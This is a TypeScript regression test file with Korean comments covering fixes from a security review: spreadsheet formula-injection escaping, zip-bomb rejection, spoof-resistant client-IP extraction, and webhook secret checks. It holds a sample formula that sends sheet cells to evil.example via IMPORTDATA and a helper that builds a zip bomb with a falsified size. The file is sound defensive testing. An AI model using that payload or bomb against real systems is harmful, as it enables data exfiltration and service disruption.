// 2026-11-01 보안 점검에서 막은 구멍들 — 다시 열리지 않게.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { deflateRawSync } from 'node:zlib';
import ExcelJS from 'exceljs';
import { cellSafe, sheetSafe } from '../lib/sheetSafe';
import { assertSafeZip, xlsxToText } from '../lib/ai/xlsx';
import { clientIp } from '../lib/ratelimit';

test('시트 수식 주입: = + - @ 로 시작하는 값은 글자로', () => {
  const attack = '=IMPORTDATA("https://evil.example/?d="&TEXTJOIN(",",1,F2:F500))';
  assert.equal(cellSafe(attack), `'${attack}`);
  assert.equal(cellSafe('+82 10 1234 5678'), "'+82 10 1234 5678");
  assert.equal(cellSafe('@SUM(A1)'), "'@SUM(A1)");
  assert.equal(cellSafe('Jane Buyer'), 'Jane Buyer');
  const t = sheetSafe({ form: { name: '=1+1', email: 'a@b.com' }, context: { query: '-2+3' }, n: 5 });
  assert.deepEqual(t, { form: { name: "'=1+1", email: 'a@b.com' }, context: { query: "'-2+3" }, n: 5 });
});

/** 항목 1개짜리 zip (deflate) */
function zipOne(name: string, content: Buffer): Buffer {
  const comp = deflateRawSync(content);
  const nameBuf = Buffer.from(name);
  const local = Buffer.alloc(30);
  local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(20, 4); local.writeUInt16LE(8, 8);
  local.writeUInt32LE(comp.length, 18); local.writeUInt32LE(1, 22); // 압축 해제 크기를 1바이트로 거짓 표기
  local.writeUInt16LE(nameBuf.length, 26);
  const cd = Buffer.alloc(46);
  cd.writeUInt32LE(0x02014b50, 0); cd.writeUInt16LE(20, 4); cd.writeUInt16LE(20, 6); cd.writeUInt16LE(8, 10);
  cd.writeUInt32LE(comp.length, 20); cd.writeUInt32LE(1, 24); cd.writeUInt16LE(nameBuf.length, 28); cd.writeUInt32LE(0, 42);
  const cdStart = 30 + nameBuf.length + comp.length;
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(1, 8); eocd.writeUInt16LE(1, 10);
  eocd.writeUInt32LE(46 + nameBuf.length, 12); eocd.writeUInt32LE(cdStart, 16);
  return Buffer.concat([local, nameBuf, comp, cd, nameBuf, eocd]);
}

test('엑셀 zip bomb: 크기를 속여도 풀기 전에 거절', () => {
  const bomb = zipOne('xl/worksheets/sheet1.xml', Buffer.alloc(80 * 1024 * 1024)); // 80MB → 약 80KB로 압축
  assert.ok(bomb.length < 200_000);
  assert.throws(() => assertSafeZip(bomb), /unsafe zip/);
  assert.doesNotThrow(() => assertSafeZip(zipOne('a.txt', Buffer.from('hello'))));
  assert.throws(() => assertSafeZip(Buffer.from('not a zip at all, just text padding......')), /unsafe zip/);
});

test('정상 엑셀 발주서는 그대로 읽힌다', async () => {
  const wb = new ExcelJS.Workbook();
  const ws = wb.addWorksheet('PO');
  ws.addRow(['Part', 'Material', 'Qty']);
  ws.addRow(['P22', 'NBR', 100]);
  const b64 = Buffer.from(await wb.xlsx.writeBuffer()).toString('base64');
  const text = await xlsxToText(b64);
  assert.match(text, /P22, NBR, 100/);
});

test('요청 한도 IP: X-Forwarded-For 첫 값으로 위장해도 프록시 헤더를 쓴다', () => {
  const req = (h: Record<string, string>) => new Request('http://x/', { headers: h });
  assert.equal(clientIp(req({ 'x-forwarded-for': '1.1.1.1, 9.9.9.9', 'x-real-ip': '9.9.9.9' })), '9.9.9.9');
  assert.equal(clientIp(req({ 'x-vercel-forwarded-for': '8.8.8.8', 'x-forwarded-for': '1.1.1.1' })), '8.8.8.8');
  // 프록시 헤더가 없으면 XFF의 마지막(가장 가까운 프록시가 붙인) 값
  assert.equal(clientIp(req({ 'x-forwarded-for': '1.1.1.1, 7.7.7.7' })), '7.7.7.7');
});

test('접수 채널: 비밀값 없이 주소만 있으면 미설정', async () => {
  const { ticketChannel } = await import('../lib/notify');
  process.env.TICKET_WEBHOOK_URL = 'https://script.google.com/macros/s/x/exec';
  delete process.env.TICKET_WEBHOOK_SECRET;
  assert.equal(ticketChannel(), null);
  process.env.TICKET_WEBHOOK_SECRET = 'a'.repeat(32);
  assert.equal(ticketChannel(), 'https://script.google.com/macros/s/x/exec');
});

